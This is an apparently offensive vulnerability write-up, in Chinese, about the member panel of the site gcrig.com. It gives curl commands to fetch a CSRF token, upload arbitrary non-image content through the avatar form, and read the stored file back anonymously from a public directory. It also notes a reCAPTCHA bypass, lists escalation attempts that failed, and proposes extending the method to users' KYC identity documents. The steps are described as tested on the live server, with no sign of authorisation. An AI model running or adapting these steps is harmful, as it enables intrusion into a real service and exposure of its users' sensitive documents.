# GCRIG 会员面板头像上传：仅扩展名白名单，任意内容落公开目录 + 匿名回读

## 0. 结论速览
| 项 | 结果 |
|---|---|
| 扩展名校验 | 有，白名单 jpeg/png/jpg/gif（服务端，现网实测） |
| 内容校验 | **无**（8 字节 PNG 魔数 + 任意 ASCII 即可通过） |
| 落盘位置 | docroot 下 `assets/global/images/`，文件名 = `Str::random(20)` + 原扩展名 |
| 匿名可读 | **是**（不带 Cookie GET 200，正文逐字节等于上传内容） |
| 升级 RCE / 同源 XSS | **否**（.php/.phtml/.svg 均被 406 拒绝） |

源码依据（审计面，非本目标拉取）：
```
app/Traits/ImageUpload.php
  allowExt = ['jpeg','png','jpg','gif','svg']     // svg 在源码里，但现网被拒
  // 只取原名扩展名，无 getimagesize / mime 内容校验
  $query->move('assets/global/images/', Str::random(20).'.'.$ext);
routes/web.php  user 组仅挂 auth / 2fa / isActive / verified      // 无 admin、无 KYC 门槛
```
同一 ImageUpload 原语在源码层还用于：KYC 证件、充值凭证、投资凭证、工单附件 ——
即这些用户敏感件与头像落在**同一个公开目录**，可匿名访问。

---

## 1. 前置条件
- 任意已登录普通用户会话（注册开放；reCAPTCHA 服务端不校验，`g-recaptcha-response` 任意非空即可，见 kb#513）。
- 账号能访问 `/account/index.php/user/settings`（只需 auth，不需要 KYC / admin）。
- 会话 Cookie：`gcrig_session=<REDACTED>`；如需 `XSRF-TOKEN` 一并带上。

---

## 2. 取 CSRF token
```bash
BASE=https://gcrig.com
SESS='<REDACTED>'

curl -sk -b "gcrig_session=$SESS" "$BASE/account/index.php/user/settings" -o settings.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' settings.html | head -1 | sed 's/.*value="//;s/"$//')
echo "$TOKEN"
# 200, 约 74000B；页面含 <input type="hidden" name="_token" value="<REDACTED>">
```

## 3. 上传任意内容（扩展名合法即可）
```bash
# 构造 payload：8 字节 PNG 魔数 + 任意标记串（不是有效 PNG，仅用于证明"内容不校验"）
printf '\x89PNG\r\n\x1a\nX31753MARK-PNG-PAYLOAD' > x31753.png

curl -sk -i -b "gcrig_session=$SESS" \
  -F "_token=$TOKEN" \
  -F "avatar=@x31753.png;type=image/png" \
  -F "first_name=AaB" \
  -F 'last_name=Cc"Dd' \
  -F "username=Zz9Qa8724" \
  -F "gender=male" \
  -F "phone=+852 91234567" \
  -F "date_of_birth=" \
  -F "city=Ee&#60" \
  -F "zip_code=" \
  -F "address=" \
  "$BASE/account/index.php/user/settings/profile-update"
```
**成功判据**：
```
HTTP/1.1 302 Found
Location: https://gcrig.com/account/index.php/user/settings
```

## 4. 回读落盘路径（同一会话）
```bash
curl -sk -b "gcrig_session=$SESS" "$BASE/account/index.php/user/settings" -o s2.html
grep -o "assets/global/images/[A-Za-z0-9]\{20\}\.[a-z]*" s2.html | head -1
# 页面里：background-image: url('https://gcrig.com/account/assets/global/images/tWawLVShXnDLiWg3AjT5.png')
```
文件名是服务端 20 位随机串，**不是**客户端上传的文件名（`x31753.png` 被丢弃），
所以必须从页面回读，不能猜。

## 5. 匿名回读（最关键的判据）
```bash
curl -sk -i "https://gcrig.com/account/assets/global/images/tWawLVShXnDLiWg3AjT5.png"
```
期望：
```
HTTP/1.1 200 OK
Content-Length: 30
Content-Type: image/png

<8 字节 89 50 4e 47 0d 0a 1a 0a> + "X31753MARK-PNG-PAYLOAD"
```
验证逐字节一致：
```bash
curl -sk "https://gcrig.com/account/assets/global/images/<NAME>.png" | xxd | head
# 89504e470d0a1a0a 5833313735 334d41524b 2d504e47 ...   => 200
```
不带任何 Cookie 也 200 → 「无鉴权读取」成立。

---

## 6. 已证否的升级路线（别重复投入）
| 尝试 | 结果 |
|---|---|
| `filename=x.php` / `.phtml` / `.phar` | 扩展名白名单拦截 |
| `avatar=@x.svg;type=image/svg+xml` | **HTTP 406 Not Acceptable**，正文 `only allow : jpeg, png, jpg, gif` |
| 同源存储型 XSS（靠 svg/html 执行脚本） | 不成立，无 html/svg 落点 |

结论：现网服务端比审计源码更严（源码允许 svg，现网拒），
因此这条只能定性为 **medium：任意内容写入公开静态目录 + 匿名读取**，
不是 RCE，也不是 JS 注入。

---

## 7. 引申面（待验证，源码层推断）
同 `ImageUpload` 原语用于 KYC 证件 / 充值凭证 / 投资凭证 / 工单附件：
这些用户上传件的落点若同为 `assets/global/images/` 且命名遵循同一规则，
则存在「敏感证件被匿名读取」的数据暴露面。验证方式同上：实名账号上传一份带唯一标记的
证件样本 → 从接口/页面回读路径 → 无 Cookie GET。文件名 20 位随机不可枚举，
但路径一旦泄露（页面、日志、客服工单互相引用）即长期可读，且无鉴权、无过期。
